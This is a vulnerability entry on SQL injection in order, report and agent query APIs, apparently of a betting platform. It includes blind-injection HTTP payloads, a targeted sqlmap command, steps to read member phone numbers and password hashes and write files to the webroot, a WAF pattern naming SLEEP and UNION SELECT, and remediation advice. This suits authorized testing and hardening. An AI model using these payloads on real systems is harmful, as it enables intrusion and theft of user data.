---
title: Business Interface SQL Injection (Reports / Orders / Agent Queries)
cve: None (implementation flaw)
severity: critical
cvss: 9.8
product: In-house report and query interfaces
versions: Any
ports: 80, 443
keywords: sqli, injection, orderNo, agentId, report, blind injection, union
entry: orderNo=1' AND SLEEP(5)--
verified: false
sources: Compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprinting

- Report/export/list interface parameters are concatenated directly into SQL: `orderNo`, `agentId`, `date`, `sort`, `order`.
- Error pages contain `SQL syntax`, `MySQL`, `ORA-`, `ODBC`.

## Prerequisites

- An account (some reports require agent or backend privileges; many sites also concatenate in front-end order queries).
- Authorized testing; avoid `SLEEP` saturating production.

## PoC

```http
### Time-based blind injection
GET /api/order/query?orderNo=20241105001'%20AND%20SLEEP(5)--%20- HTTP/1.1
Authorization: Bearer <token>

### Boolean-based blind injection
GET /api/report/bet?agentId=1'%20AND%201=1--%20- HTTP/1.1
GET /api/report/bet?agentId=1'%20AND%201=2--%20- HTTP/1.1
```

```bash
# sqlmap targeting specific parameters (low concurrency to avoid triggering rate controls)
sqlmap -r req.txt -p orderNo --batch --level 2 --risk 2 --threads 2 --dbms mysql
```

## Exploitation Steps

1. First perform single-quote probing (error/500/latency differences) to confirm the injection point.
2. Confirm with time-based blind injection (`SLEEP(3)` comparison), then `UNION SELECT version(),database()`.
3. Read key tables: `member` (phone numbers/password hashes), `order`, `withdraw`, `admin_user`.
4. With `FILE` privilege, use `INTO OUTFILE` to write to the webroot; otherwise use UDF or data-only reads.
5. Evidence: latency comparison between the two requests + `version()` output; in the report, list only table and column names, do not export data.

## Remediation and Mitigation (Hardening)

- Use parameterized queries everywhere (prepared statements); forbid string-concatenated SQL.
- Least privilege for DB accounts (no `FILE`, no cross-database access); uniform error pages (no SQL output).
- WAF blocks `SLEEP(`, `UNION SELECT`, `--` combinations; add rate limiting to query interfaces.

## References

- OWASP WSTG-INPV-05; sqlmap documentation.
